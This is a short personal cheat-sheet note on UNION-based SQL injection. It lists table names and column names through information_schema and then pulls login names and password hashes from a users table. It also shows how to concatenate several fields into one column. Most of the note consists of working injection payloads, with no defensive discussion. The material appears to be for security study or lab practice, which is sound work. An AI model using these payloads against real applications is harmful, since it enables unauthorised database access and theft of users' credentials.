---
tags:
  - web
  - sqli
  - union
  - exfiltration
---
# SQLi - Database Recon (`information_schema`) & Concatenation

For non-Oracle databases (PostgreSQL, MySQL, MSSQL), use `information_schema` once you know the column count and which columns accept strings.

## Step 1: List All Table Names
```sql
' UNION SELECT table_name, NULL FROM information_schema.tables--
```
*(Look for target tables such as `users_abc123`.)*

## Step 2: List Column Names in the Target Table
```sql
' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name='users_abc123'--
```

## Step 3: Exfiltrate the Data
```sql
' UNION SELECT login_user, password_hash FROM users_abc123--
```

## Retrieving Multiple Values in a Single Column
When only **one** column displays text, concatenate multiple fields using `||` (standard in Oracle/PostgreSQL/SQLite):
```sql
' UNION SELECT username || '~' || password FROM users--
```

## Related
- [[SQLi - UNION Attacks & Column Enumeration]]
- [[SQLi - Core Concepts & Commenting Out Queries]]